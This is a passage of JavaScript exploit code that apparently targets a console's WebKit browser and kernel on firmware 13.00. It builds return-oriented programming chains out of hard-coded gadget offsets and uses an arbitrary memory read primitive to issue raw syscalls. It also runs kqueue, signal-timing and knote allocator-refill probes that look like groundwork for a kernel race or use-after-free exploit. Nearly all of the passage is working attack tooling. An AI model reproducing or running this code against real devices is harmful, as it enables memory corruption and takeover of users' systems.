badSec: [badSec, badSecErr],
add: [add, addErr], wait: [wait, waitErr],
elapsedMs: elapsedMs, ident: ident, filter: filter
};
} finally {
if (kq >= 0) try { sc(SYS.close, kq); } catch (_) {}
}
};
const hrtDirectedSignalProof = async function () {
const SIGWINCH = 28, EINTR = 4;
if (!workerWired || !rpc)
return { proof: "HRT-DIRECTED-SIGNAL-SAFE", passed: false,
stage: "worker", error: "NO-WORKER" };
const sa = alloc(0x20), oldSa = alloc(0x20);
const mask = alloc(0x10), tid = alloc(8);
const delay = alloc(0x10), req = alloc(0x10), rem = alloc(0x10);
const started = alloc(8), sleepRet = alloc(8), killRet = alloc(8);
const killDone = alloc(8);
sa.u8.fill(0); oldSa.u8.fill(0); mask.u8.fill(0); tid.u8.fill(0);
delay.u8.fill(0); req.u8.fill(0); rem.u8.fill(0);
started.u8.fill(0); sleepRet.u8.fill(0); killRet.u8.fill(0);
killDone.u8.fill(0);
sleepRet.dv.setUint32(0, 0x7f7f7f7f, true);
killRet.dv.setUint32(0, 0x7f7f7f7f, true);
put(sa.dv, 0, G.POP_RAX_RET.add32(1));
sa.dv.setUint32(8, 0, true);
delay.dv.setUint32(8, 50000000, true);
req.dv.setUint32(8, 300000000, true);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
let installed = false, task = null, sawStart = false;
let workerDone = false;
try {
let rc = sc(SYS.sigprocmask, 0, 0, mask.addr).i32;
const mask0 = mask.dv.getUint32(0, true) >>> 0;
if (rc !== 0 || (mask0 & 0x08000000))
return { proof: "HRT-DIRECTED-SIGNAL-SAFE", passed: false,
stage: "mask", rc: rc,
sigwinchBlocked: !!(mask0 & 0x08000000) };
rc = sc(SYS.thr_self, tid.addr).i32;
const mainTid = tid.dv.getUint32(0, true) >>> 0;
if (rc !== 0 || !mainTid)
return { proof: "HRT-DIRECTED-SIGNAL-SAFE", passed: false,
stage: "thr_self", rc: rc, tid: mainTid };
rc = sc(SYS.sigaction, SIGWINCH, sa.addr, oldSa.addr).i32;
if (rc !== 0)
return { proof: "HRT-DIRECTED-SIGNAL-SAFE", passed: false,
stage: "sigaction", rc: rc, errno: getErrno() };
installed = true;
const b = chain(wrkCtx)
.store(started.addr, 1)
.args([delay.addr, 0])
.call(stubAddr.get(SYS.nanosleep))
.saveRax(sleepRet.addr)
.args([mainTid, SIGWINCH])
.call(stubAddr.get(SYS.thr_kill))
.saveRax(killRet.addr)
.store(killDone.addr, 1)
.end();
layout(wrkCtx, b.insts, b.targetIdx);
task = rpc("fire", wrkCtx.S.low, wrkCtx.S.hi);
const startDeadline = Date.now() + 250;
while (Date.now() < startDeadline) {
if ((p.read4(started.addr) >>> 0) === 1) {
sawStart = true; break;
}
}
if (!sawStart) {
await Promise.race([
Promise.resolve(task).then(function () { workerDone = true; },
function () { workerDone = true; }),
new Promise(function (resolve) { setTimeout(resolve, 750); })
]);
return { proof: "HRT-DIRECTED-SIGNAL-SAFE", passed: false,
stage: "worker-start-timeout",
workerDone: workerDone,
handlerRestoreDeferred: !workerDone };
}
const t0 = Date.now();
const nr = sc(SYS.nanosleep, req.addr, rem.addr).i32;
const en = nr === -1 ? getErrno() : 0;
const elapsedMs = Date.now() - t0;
await Promise.race([
Promise.resolve(task).then(function () { workerDone = true; },
function () { workerDone = true; }),
new Promise(function (resolve) {
setTimeout(resolve, 500);
})
]);
const wrSleep = sleepRet.dv.getInt32(0, true);
const wrKill = killRet.dv.getInt32(0, true);
const didKill = (p.read4(killDone.addr) >>> 0) === 1;
return {
proof: "HRT-DIRECTED-SIGNAL-SAFE", firmware: key,
noHrtObject: true, passed: workerDone && wrSleep === 0
&& didKill && wrKill === 0 && nr === -1 && en === EINTR
&& elapsedMs < 250,
mainTid: mainTid, workerStarted: sawStart,
workerDone: workerDone, workerSleep: wrSleep,
killDone: didKill, thrKill: wrKill,
nanosleep: nr, errno: en, elapsedMs: elapsedMs,
handlerRestoreDeferred: !workerDone
};
} finally {
if (installed && (!task || workerDone)) {
try { sc(SYS.sigaction, SIGWINCH, oldSa.addr, 0); } catch (_) {}
}
}
};
const hrtWaitSignalProof = async function () {
const EVFILT_HRT = -15, EV_ADD = 0x0001;
const EV_ONESHOT = 0x0010, SIGWINCH = 28, EINTR = 4;
if (!workerWired || !rpc)
return { proof: "HRT-WAIT-SIGNAL-SAFE", passed: false,
stage: "worker", error: "NO-WORKER" };
const sa = alloc(0x20), oldSa = alloc(0x20);
const mask = alloc(0x10), tid = alloc(8);
const delay = alloc(0x10), started = alloc(8);
const sleepRet = alloc(8), killRet = alloc(8), killDone = alloc(8);
const bt = alloc(0x10), kev = alloc(0x20);
const out = alloc(0x20), timeout = alloc(0x10);
sa.u8.fill(0); oldSa.u8.fill(0); mask.u8.fill(0); tid.u8.fill(0);
delay.u8.fill(0); started.u8.fill(0);
sleepRet.u8.fill(0); killRet.u8.fill(0); killDone.u8.fill(0);
sleepRet.dv.setUint32(0, 0x7f7f7f7f, true);
killRet.dv.setUint32(0, 0x7f7f7f7f, true);
bt.u8.fill(0); kev.u8.fill(0); out.u8.fill(0); timeout.u8.fill(0);
put(sa.dv, 0, G.POP_RAX_RET.add32(1));
sa.dv.setUint32(8, 0, true);
delay.dv.setUint32(8, 100000000, true);
bt.dv.setUint32(8, 0, true);
bt.dv.setUint32(12, 0x80000000, true);
timeout.dv.setUint32(0, 2, true);
kev.dv.setUint32(0, 8, true);
kev.dv.setInt16(8, EVFILT_HRT, true);
kev.dv.setUint16(10, EV_ADD | EV_ONESHOT, true);
put(kev.dv, 16, bt.addr);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const waitTask = async function (task, ms) {
if (!task) return true;
let done = false;
await Promise.race([
Promise.resolve(task).then(function () { done = true; },
function () { done = true; }),
new Promise(function (resolve) { setTimeout(resolve, ms); })
]);
return done;
};
let kq = -1, installed = false, task = null;
let armed = false, workerDone = false, sawStart = false;
let timerConsumed = false;
try {
let rc = sc(SYS.sigprocmask, 0, 0, mask.addr).i32;
const mask0 = mask.dv.getUint32(0, true) >>> 0;
if (rc !== 0 || (mask0 & 0x08000000))
return { proof: "HRT-WAIT-SIGNAL-SAFE", passed: false,
stage: "mask", rc: rc,
sigwinchBlocked: !!(mask0 & 0x08000000) };
rc = sc(SYS.thr_self, tid.addr).i32;
const mainTid = tid.dv.getUint32(0, true) >>> 0;
if (rc !== 0 || !mainTid)
return { proof: "HRT-WAIT-SIGNAL-SAFE", passed: false,
stage: "thr_self", rc: rc, tid: mainTid };
rc = sc(SYS.thr_kill, mainTid, 0).i32;
if (rc !== 0)
return { proof: "HRT-WAIT-SIGNAL-SAFE", passed: false,
stage: "thr-kill-preflight", rc: rc,
errno: getErrno(), tid: mainTid };
rc = sc(SYS.sigaction, SIGWINCH, sa.addr, oldSa.addr).i32;
if (rc !== 0)
return { proof: "HRT-WAIT-SIGNAL-SAFE", passed: false,
stage: "sigaction", rc: rc, errno: getErrno() };
installed = true;
kq = sc(SYS.kqueue).i32;
if (kq < 0)
return { proof: "HRT-WAIT-SIGNAL-SAFE", passed: false,
stage: "kqueue", rc: kq, errno: getErrno() };
const b = chain(wrkCtx)
.store(started.addr, 1)
.args([delay.addr, 0])
.call(stubAddr.get(SYS.nanosleep))
.saveRax(sleepRet.addr)
.args([mainTid, SIGWINCH])
.call(stubAddr.get(SYS.thr_kill))
.saveRax(killRet.addr)
.store(killDone.addr, 1)
.end();
layout(wrkCtx, b.insts, b.targetIdx);
task = rpc("fire", wrkCtx.S.low, wrkCtx.S.hi);
const startDeadline = Date.now() + 250;
while (Date.now() < startDeadline) {
if ((p.read4(started.addr) >>> 0) === 1) {
sawStart = true; break;
}
}
if (!sawStart) {
workerDone = await waitTask(task, 750);
return { proof: "HRT-WAIT-SIGNAL-SAFE", passed: false,
stage: "worker-start-timeout",
workerDone: workerDone };
}
const add = sc(SYS.kevent, kq, kev.addr, 1, 0, 0, 0).i32;
const addErr = add < 0 ? getErrno() : 0;
armed = add === 0;
if (!armed) {
workerDone = await waitTask(task, 750);
return { proof: "HRT-WAIT-SIGNAL-SAFE", passed: false,
stage: "add", add: [add, addErr],
workerDone: workerDone };
}
const t0 = Date.now();
const firstWait = sc(SYS.kevent, kq, 0, 0, out.addr, 1,
timeout.addr).i32;
const firstErr = firstWait < 0 ? getErrno() : 0;
const elapsedMs = Date.now() - t0;
workerDone = await waitTask(task, 750);
const wrSleep = sleepRet.dv.getInt32(0, true);
const wrKill = killRet.dv.getInt32(0, true);
const didKill = (p.read4(killDone.addr) >>> 0) === 1;
let consume = firstWait, consumeErr = firstErr;
let ident = 0, filter = 0, outFlags = 0;
if (firstWait === -1 && firstErr === EINTR && workerDone) {
out.u8.fill(0);
consume = sc(SYS.kevent, kq, 0, 0, out.addr, 1,
timeout.addr).i32;
consumeErr = consume < 0 ? getErrno() : 0;
}
if (consume > 0) {
ident = out.dv.getUint32(0, true) >>> 0;
filter = out.dv.getInt16(8, true);
outFlags = out.dv.getUint16(10, true) >>> 0;
}
timerConsumed = consume === 1
&& ident === 8 && filter === EVFILT_HRT
&& !(outFlags & 0x4000);
const passed = workerDone && wrSleep === 0 && didKill && wrKill === 0
&& firstWait === -1 && firstErr === EINTR
&& elapsedMs < 450 && timerConsumed;
return {
proof: "HRT-WAIT-SIGNAL-SAFE", firmware: key,
evDeleteCalled: false, uafAttempted: false,
passed: passed, mainTid: mainTid,
workerStarted: sawStart, workerDone: workerDone,
workerSleep: wrSleep, killDone: didKill, thrKill: wrKill,
add: [add, addErr],
firstWait: [firstWait, firstErr],
elapsedMs: elapsedMs,
consume: [consume, consumeErr],
timerConsumed: timerConsumed,
cleanupDeferred: armed && !(workerDone && timerConsumed),
ident: ident, filter: filter,
outFlags: "0x" + outFlags.toString(16)
};
} finally {
if (kq >= 0 && (!armed || (workerDone && timerConsumed))) {
try { sc(SYS.close, kq); } catch (_) {}
}
if (installed && (!task || workerDone)) {
try { sc(SYS.sigaction, SIGWINCH, oldSa.addr, 0); } catch (_) {}
}
}
};
let hrtUmaKnoteRefillActive = false;
const hrtUmaKnoteRefillProof = function (count, core) {
const PROOF = "HRT-UMA-KNOTE-REFILL-SAFE";
const EVFILT_USER = -11;
const EV_ADD = 0x0001, EV_CLEAR = 0x0020;
const RET = G.POP_RAX_RET.add32(1);
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const RDTSC_RVA = 0x5190;
const RDTSC_BYTES = [
0x0f,0x31,0x89,0xc0,0x48,0xc1,0xe2,0x20,
0x48,0x09,0xd0,0xc3
];
const CANARY0 = 0x4b4e4f54;
const CANARY1 = 0x5245464c;
count = count === undefined ? 258 : Number(count);
core = core === undefined ? -1 : Number(core);
const result = {
proof: PROOF, firmware: key, passed: false,
destructiveWorkAttempted: false,
kernelExploitWorkAttempted: false,
kernelRaceAttempted: false, kernelWriteAttempted: false,
uafAttempted: false, hrtObjectCreated: false,
noHrtObject: true, noSignal: true,
filterType: "EVFILT_USER-only",
allocatorObserved: "dedicated KNOTE UMA zone",
requested: { count: count, core: core },
nativeSingleChain: true,
samplesAreTscCycles: true,
schedulingMutated: false,
affinity: {}, kqueue: {}, signatures: {},
samples: [], failedAdds: [], statistics: null,
guardsIntact: false, cleanupVerified: false,
stage: null, error: null
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
if (key !== "13.00") return reject("fw13.00-only");
if (!Number.isFinite(count) || Math.floor(count) !== count
|| count < 1 || count > 512
|| !Number.isFinite(core) || Math.floor(core) !== core
|| core < -1 || core >= 128)
return reject("arguments",
"count must be 1..512 and core must be -1 or 0..127");
if (hrtUmaKnoteRefillActive || hrtPinnedPhaseActive
|| hrtA4TransactionActive || hrtWorkerPausePathActive
|| hrtPinnedPhaseUnknown || hrtDeferredState
|| hrtDeferredKqs.length || hrtDeferredFds.length)
return reject("timing-or-deferred-state-present");
const required = [SYS.kqueue, SYS.kevent, SYS.close,
SYS.cpuset_getaffinity, SYS.cpuset_setaffinity];
const missing = required.filter(function (nr) {
return !stubAddr.has(nr);
});
if (missing.length)
return reject("missing-genuine-stub", missing);
const rdtsc = libkernelBase.add32(RDTSC_RVA);
const got = [];
let sigOk = true;
try {
for (let i = 0; i < RDTSC_BYTES.length; i++)
got.push(p.read1(rdtsc.add32(i)) & 0xff);
} catch (e) {
sigOk = false;
result.signatures.error = (e && e.message)
? e.message : String(e);
}
for (let i = 0; sigOk && i < RDTSC_BYTES.length; i++)
sigOk = got[i] === RDTSC_BYTES[i];
result.signatures.rdtsc = {
module: "libkernel", rva: "0x5190",
expected: hexBytes(RDTSC_BYTES), got: hexBytes(got),
matched: sigOk
};
if (!sigOk) return reject("rdtsc-signature");
const saved = alloc(0x10), one = alloc(0x10);
const pinnedRead = alloc(0x10), restoredRead = alloc(0x10);
const changes = alloc(count * 0x20 + 0x10);
const tsc = alloc(count * 0x10 + 0x10);
const addRc = alloc(count * 8 + 0x10);
const nativeCtx = makeCtx("uma-knote-refill",
Math.max(0x4000, count * 0x100 + 0x1000));
saved.u8.fill(0); one.u8.fill(0);
pinnedRead.u8.fill(0); restoredRead.u8.fill(0);
changes.u8.fill(0); tsc.u8.fill(0); addRc.u8.fill(0);
if (!nativeCtx) return reject("context-allocation");
const changeGuardAt = count * 0x20;
const tscGuardAt = count * 0x10;
const rcGuardAt = count * 8;
[changes, tsc, addRc].forEach(function (b, i) {
const at = i === 0 ? changeGuardAt
: (i === 1 ? tscGuardAt : rcGuardAt);
b.dv.setUint32(at, CANARY0, true);
b.dv.setUint32(at + 4, CANARY1, true);
b.dv.setUint32(at + 8,
(CANARY0 ^ 0xffffffff) >>> 0, true);
b.dv.setUint32(at + 12,
(CANARY1 ^ 0xffffffff) >>> 0, true);
});
for (let i = 0; i < count; i++) {
const at = i * 0x20;
const ident = (0x554d0000 + i) >>> 0;
put(changes.dv, at, ident);
changes.dv.setInt16(at + 8, EVFILT_USER, true);
changes.dv.setUint16(at + 10, EV_ADD | EV_CLEAR, true);
changes.dv.setUint32(at + 12, 0, true);
put(changes.dv, at + 16, 0);
put(changes.dv, at + 24, (0x4b4e0000 + i) >>> 0);
}
const maskEqual = function (a, b) {
for (let i = 0; i < 0x10; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const readAffinity = function (dst) {
dst.u8.fill(0);
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
};
const setAffinity = function (src) {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
};
const guardOk = function (b, at) {
return b.dv.getUint32(at, true) === CANARY0
&& b.dv.getUint32(at + 4, true) === CANARY1
&& b.dv.getUint32(at + 8, true)
=== ((CANARY0 ^ 0xffffffff) >>> 0)
&& b.dv.getUint32(at + 12, true)
=== ((CANARY1 ^ 0xffffffff) >>> 0);
};
const tscDelta = function (at) {
const alo = tsc.dv.getUint32(at, true) >>> 0;
const ahi = tsc.dv.getUint32(at + 4, true) >>> 0;
const blo = tsc.dv.getUint32(at + 8, true) >>> 0;
const bhi = tsc.dv.getUint32(at + 12, true) >>> 0;
let lo = blo - alo, borrow = 0;
if (lo < 0) { lo += 4294967296; borrow = 1; }
const hi = (bhi - ahi - borrow) >>> 0;
if (hi > 0x1fffff) return null;
return hi * 4294967296 + lo;
};
let kq = -1, pinAttempted = false, chainReturned = false;
let closeRc = null, restoreRc = null, restoreRetryRc = null;
let restoredRc = null;
try {
const savedRc = readAffinity(saved);
result.affinity.savedRead = savedRc;
if (savedRc !== 0) throw new Error("get-affinity");
if (core < 0) {
for (let w = 3; w >= 0 && core < 0; w--) {
const bits = saved.dv.getUint32(w * 4, true) >>> 0;
for (let bit = 31; bit >= 0; bit--) {
if (bits & ((1 << bit) >>> 0)) {
core = w * 32 + bit;
break;
}
}
}
}
if (core < 0
|| !(saved.dv.getUint32(((core / 32) | 0) * 4,
true) & ((1 << (core & 31)) >>> 0)))
throw new Error("core-not-in-saved-mask");
result.requested.core = core;
one.dv.setUint32(((core / 32) | 0) * 4,
(1 << (core & 31)) >>> 0, true);
pinAttempted = true;
result.schedulingMutated = true;
const setRc = setAffinity(one);
const checkRc = readAffinity(pinnedRead);
result.affinity.set = setRc;
result.affinity.pinnedRead = checkRc;
result.affinity.pinnedVerified = setRc === 0
&& checkRc === 0 && maskEqual(one, pinnedRead);
if (!result.affinity.pinnedVerified)
throw new Error("pin-verification");
kq = sc(SYS.kqueue).i32;
result.kqueue.fd = kq;
if (kq < 0) throw new Error("kqueue");
let b = chain(nativeCtx);
for (let i = 0; i < count; i++) {
b = b.call(rdtsc)
.saveRax(tsc.addr.add32(i * 0x10))
.args([kq, changes.addr.add32(i * 0x20),
1, 0, 0, 0])
.rawRepeat(RET, 1)
.call(stubAddr.get(SYS.kevent))
.saveRax(addRc.addr.add32(i * 8))
.rawRepeat(RET, 1)
.call(rdtsc)
.saveRax(tsc.addr.add32(i * 0x10 + 8))
.rawRepeat(RET, 1);
}
const native = b.end();
hrtUmaKnoteRefillActive = true;
fireCtx(nativeCtx, native.insts, native.targetIdx);
chainReturned = true;
} catch (e) {
result.error = (e && e.message) ? e.message : String(e);
if (!result.stage) result.stage = "measure";
} finally {
if (kq >= 0) {
try { closeRc = sc(SYS.close, kq).i32; }
catch (_) { closeRc = null; }
}
result.kqueue.close = closeRc;
result.kqueue.closeVerified = kq >= 0 && closeRc === 0;
if (pinAttempted) {
try { restoreRc = setAffinity(saved); }
catch (_) { restoreRc = null; }
try { restoredRc = readAffinity(restoredRead); }
catch (_) { restoredRc = null; }
if (restoreRc !== 0 || restoredRc !== 0
|| !maskEqual(saved, restoredRead)) {
try { restoreRetryRc = setAffinity(saved); }
catch (_) { restoreRetryRc = null; }
try { restoredRc = readAffinity(restoredRead); }
catch (_) { restoredRc = null; }
}
}
result.affinity.restore = restoreRc;
result.affinity.restoreRetry = restoreRetryRc;
result.affinity.restoredRead = restoredRc;
result.affinity.restoredVerified = !pinAttempted
|| ((restoreRc === 0 || restoreRetryRc === 0)
&& restoredRc === 0
&& maskEqual(saved, restoredRead));
result.schedulingMutated = pinAttempted
&& !result.affinity.restoredVerified;
hrtUmaKnoteRefillActive = false;
}
if (chainReturned) {
for (let i = 0; i < count; i++) {
const rc = addRc.dv.getInt32(i * 8, true);
const cycles = tscDelta(i * 0x10);
result.samples.push(cycles);
if (rc !== 0) result.failedAdds.push({ index: i, rc: rc });
}
}
result.guardsIntact = guardOk(changes, changeGuardAt)
&& guardOk(tsc, tscGuardAt) && guardOk(addRc, rcGuardAt);
const valid = result.samples.filter(function (v) {
return v !== null && Number.isFinite(v) && v >= 0;
});
if (valid.length) {
const sorted = valid.slice().sort(function (a, b) {
return a - b;
});
const ranked = result.samples.map(function (cycles, index) {
return { index: index, cycles: cycles };
}).filter(function (x) { return x.cycles !== null; })
.sort(function (a, b) { return b.cycles - a.cycles; })
.slice(0, 16);
result.statistics = {
min: sorted[0],
p50: sorted[(sorted.length / 2) | 0],
p90: sorted[Math.floor((sorted.length - 1) * 0.90)],
p99: sorted[Math.floor((sorted.length - 1) * 0.99)],
max: sorted[sorted.length - 1],
highest: ranked
};
}
result.cleanupVerified = result.kqueue.closeVerified
&& result.affinity.restoredVerified;
result.passed = chainReturned
&& result.samples.length === count
&& valid.length === count
&& result.failedAdds.length === 0
&& result.guardsIntact && result.cleanupVerified;
if (!result.stage) {
if (!chainReturned) result.stage = "native-chain";
else if (result.failedAdds.length) result.stage = "user-add";
else if (valid.length !== count) result.stage = "tsc-sample";
else if (!result.guardsIntact) result.stage = "guard";
else if (!result.kqueue.closeVerified) result.stage = "close";
else if (!result.affinity.restoredVerified)
result.stage = "restore-affinity";
}
return result;
};
const hrtUserKeventSignalProof = async function (changeCount) {
const PROOF = "HRT-USER-KEVENT-SIGNAL-SAFE";
const EVFILT_USER = -11;
const EV_ADD = 0x0001, EV_DELETE = 0x0002;
const EV_CLEAR = 0x0020, EV_ERROR = 0x4000;
const NOTE_FFCOPY = 0xc0000000;
const NOTE_TRIGGER = 0x01000000;
const SIGWINCH = 28;
const GATE_ID = 0x47415445;
const FILLER_ID = 0x46494c4c;
const FINAL_ID = 0x46494e4c;
const GATE_UDATA = 0x47544531;
const FINAL_UDATA = 0x464e4c31;
const STARTED = 0x53544152;
const EVENT_OK = 0x45564f4b;
const SIGNAL_DONE = 0x53494744;
const WORKER_DONE = 0x57444f4e;
const WORKER_ABORT = 0x41424f52;
const MAIN_ENTERED = 0x4d41494e;
const MAIN_RETURNED = 0x5245544e;
const RET_SENTINEL = 0x6f17a2c5;
const CANARY0 = 0xa17ec04d, CANARY1 = 0x59b3d26f;
changeCount = changeCount === undefined
? 8192 : (changeCount | 0);
const result = {
proof: PROOF, firmware: key, passed: false,
stage: null, error: null,
destructiveWorkAttempted: false,
kernelExploitWorkAttempted: false,
kernelRaceAttempted: false,
kernelWriteAttempted: false,
uafAttempted: false, hrtObjectCreated: false,
noHrtObject: true, filterType: "EVFILT_USER-only",
benignKernelObjectsCreated: true,
kernelObjects: ["one kqueue",
"three persistent EVFILT_USER knotes"],
ordinaryChangeAllocatorChurnExpected: true,
schedulingMutated: false, jitUsed: false,
signalUsed: true, signal: "SIGWINCH",
bounded: true, changeCount: changeCount,
measuredMainKeventCalls: 1,
signalPostAcceptedBeforeFinalProcessed: false,
signalHandlerDeliveryBeforeFinalObserved: false,
readyForRisk: false,
gates: [], worker: null, main: null,
ordering: null, cleanup: null
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
if (key !== "13.00") return reject("fw13.00-only");
if (!workerWired || !rpc)
return reject("worker", "NO-WORKER");
if (changeCount < 256 || changeCount > 16384)
return reject("change-count", "must be 256..16384");
const wk = function (rva) { return g(rva); };
const lk = function (rva) {
return libkernelBase.add32(rva);
};
if (!G.POP_R8_RET || !G.POP_R9_RET)
return reject("six-argument-gadgets");
const gateSpecs = [
{ name: "POP_RAX_RET", addr: wk(off.wk_POP_RAX_RET),
bind: "POP_RAX_RET", bytes: [0x58,0xc3] },
{ name: "POP_RCX_RET", addr: wk(off.wk_POP_RCX_RET),
bind: "POP_RCX_RET", bytes: [0x59,0xc3] },
{ name: "POP_RDX_RET", addr: wk(off.wk_POP_RDX_RET),
bind: "POP_RDX_RET", bytes: [0x5a,0xc3] },
{ name: "POP_RDI_RET", addr: wk(off.wk_POP_RDI_RET),
bind: "POP_RDI_RET", bytes: [0x5f,0xc3] },
{ name: "POP_RSI_RET", addr: wk(off.wk_POP_RSI_RET),
bind: "POP_RSI_RET", bytes: [0x5e,0xc3] },
{ name: "POP_R8_RET", addr: G.POP_R8_RET,
bind: "POP_R8_RET", rexTolerant: true,
bytes: [0x41,0x58,0xc3] },
{ name: "POP_R9_RET", addr: G.POP_R9_RET,
bind: "POP_R9_RET", rexTolerant: true,
bytes: [0x41,0x59,0xc3] },
{ name: "POP_R8_RET", addr: G.POP_R8_RET,
bind: "POP_R8_RET", rexTolerant: true,
bytes: [0x41,0x58,0xc3] },
{ name: "POP_R9_RET", addr: G.POP_R9_RET,
bind: "POP_R9_RET", rexTolerant: true,
bytes: [0x41,0x59,0xc3] },
{ name: "POP_RSP_RET", addr: wk(0x6f017),
bytes: [0x5c,0xc3] },
{ name: "MOV_PTR_RDI_RAX_RET",
addr: wk(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
bind: "MOV_RDI_RAX_RET",
bytes: [0x48,0x89,0x07,0xc3] },
{ name: "LEAVE_RET", addr: wk(off.wk_LEAVE_RET),
bind: "LEAVE_RET", bytes: [0xc9,0xc3] },
{ name: "ADD_RAX_RCX_RET", addr: wk(0x80f67),
bytes: [0x48,0x01,0xc8,0xc3] },
{ name: "CMOVE_RAX_RCX_RET", addr: wk(0x91fae),
bytes: [0x48,0x0f,0x44,0xc1,0xc3] },
{ name: "PUSH_RAX_RET", addr: wk(0x58dd3),
bytes: [0x50,0xc3] },
{ name: "CPUID_WEBKIT_SERIALIZER", addr: wk(0x4af150),
bytes: [0x53,0x89,0xf1,0x89,0xf8,0x0f,0xa2,0x89,
0xc9,0x48,0xc1,0xe2,0x20,0x48,0xc1,0xe3,
0x20,0x89,0xc0,0x48,0x09,0xca,0x48,0x09,
0xd8,0x5b,0xc3] },
{ name: "RDTSC13", addr: lk(0x5190),
bytes: [0x0f,0x31,0x89,0xc0,0x48,0xc1,0xe2,0x20,
0x48,0x09,0xd0,0xc3] },
{ name: "KEVENT_STUB",
addr: stubAddr.get(SYS.kevent),
bytes: [0x48,0xc7,0xc0,0x6b,0x01,0x00,0x00,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3] },
{ name: "THR_KILL_STUB",
addr: stubAddr.get(SYS.thr_kill),
bytes: [0x48,0xc7,0xc0,0xb1,0x01,0x00,0x00,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3] }
];
let allGates = true;
for (let i = 0; i < gateSpecs.length; i++) {
const s = gateSpecs[i], got = [];
let readError = null;
try {
for (let j = 0; j < s.bytes.length; j++)
got.push(p.read1(s.addr.add32(j)) & 0xff);
} catch (e) {
readError = (e && e.message)
? e.message : String(e);
}
let bytesOk = !readError
&& got.length === s.bytes.length;
for (let j = 0; bytesOk && j < s.bytes.length; j++) {
const rexOk = !!s.rexTolerant && j === 0
&& (got[j] & 0xf0) === 0x40
&& (got[j] & 0x09) === (s.bytes[j] & 0x09);
bytesOk = got[j] === s.bytes[j] || rexOk;
}
const bindingOk = !s.bind
|| (!!G[s.bind] && sameI64(G[s.bind], s.addr));
const matched = bytesOk && bindingOk;
allGates = allGates && matched;
result.gates.push({ name: s.name, matched: matched,
bindingMatched: bindingOk,
expected: hexBytes(s.bytes), got: hexBytes(got),
error: readError });
}
if (!allGates) return reject("runtime-byte-gate");
const memcmpTarget = hrtVerifiedMemcmpTarget();
if (!memcmpTarget)
return reject("userland-memcmp-signature");
const T = {
popRax: wk(off.wk_POP_RAX_RET),
popRcx: wk(off.wk_POP_RCX_RET),
popRdx: wk(off.wk_POP_RDX_RET),
popRdi: wk(off.wk_POP_RDI_RET),
popRsi: wk(off.wk_POP_RSI_RET),
popRsp: wk(0x6f017),
store: wk(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
leave: wk(off.wk_LEAVE_RET),
add: wk(0x80f67), cmove: wk(0x91fae),
pushRax: wk(0x58dd3), cpuid: wk(0x4af150),
rdtsc: lk(0x5190),
ret: wk(off.wk_POP_RAX_RET).add32(1)
};
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const ctxStart = function (c) {
return p.read8(c.P.add32(off.pivot_view_sp));
};
const setKev = function (b, at, ident, flags, fflags,
data, udata) {
put(b.dv, at, ident);
b.dv.setInt16(at + 8, EVFILT_USER, true);
b.dv.setUint16(at + 10, flags >>> 0, true);
b.dv.setUint32(at + 12, fflags >>> 0, true);
put(b.dv, at + 16, data || 0);
put(b.dv, at + 24, udata || 0);
};
const guarded = function (sentinel) {
const b = alloc(0x10);
b.u8.fill(0);
if (sentinel !== undefined) {
b.dv.setUint32(0, sentinel >>> 0, true);
b.dv.setUint32(4,
(sentinel ^ 0xffffffff) >>> 0, true);
}
b.dv.setUint32(8, CANARY0, true);
b.dv.setUint32(12, CANARY1, true);
return b;
};
const guardOk = function (b) {
return b.dv.getUint32(8, true) === CANARY0
&& b.dv.getUint32(12, true) === CANARY1;
};
const terminal = function (markerAddr, marker) {
return [
T.popRax, marker, T.popRdi, markerAddr, T.store,
T.popRax, JSVALUE_UNDEFINED, T.leave
];
};
const branchSuffix = function (delta, continueStart,
abortStart) {
return { insts: [
T.popRcx, delta, T.add,
T.popRax, T.popRdx,
T.popRcx, T.popRsp,
T.cmove, T.pushRax,
continueStart,
T.popRsp, abortStart
], pushOffset: 8 };
};
const readQword = function (b) {
return { lo: b.dv.getUint32(0, true) >>> 0,
hi: b.dv.getUint32(4, true) >>> 0 };
};
const qwordIs = function (b, lo, hi) {
return b.dv.getUint32(0, true) === (lo >>> 0)
&& b.dv.getUint32(4, true) === ((hi || 0) >>> 0);
};
const u64Cmp = function (a, b) {
if ((a.hi >>> 0) !== (b.hi >>> 0))
return (a.hi >>> 0) < (b.hi >>> 0) ? -1 : 1;
if ((a.lo >>> 0) === (b.lo >>> 0)) return 0;
return (a.lo >>> 0) < (b.lo >>> 0) ? -1 : 1;
};
const sameBytes = function (a, b, n) {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const waitForTask = async function (task, ms) {
if (!task) return true;
let done = false;
await Promise.race([
Promise.resolve(task).then(function () { done = true; },
function () { done = true; }),
new Promise(function (resolve) {
setTimeout(resolve, ms);
})
]);
return done;
};
const sa = alloc(0x20), oldSa = alloc(0x20);
const verifySa = alloc(0x20), maskBefore = alloc(0x10);
const maskAfter = alloc(0x10), tid = alloc(8);
const setup = alloc(0x60);
const changes = alloc(changeCount * 0x20 + 0x10);
const workerGateOut = alloc(0x20);
const workerGateExpected = alloc(0x20);
const workerPostOut = alloc(0x20);
const mainFinalOut = alloc(0x20);
const workerTimeout = alloc(0x10), zeroTimeout = alloc(0x10);
const settleDelay = alloc(0x10), drainDelay = alloc(0x10);
const del = alloc(0x20);
const workerStarted = guarded();
const workerGateRet = guarded(RET_SENTINEL);
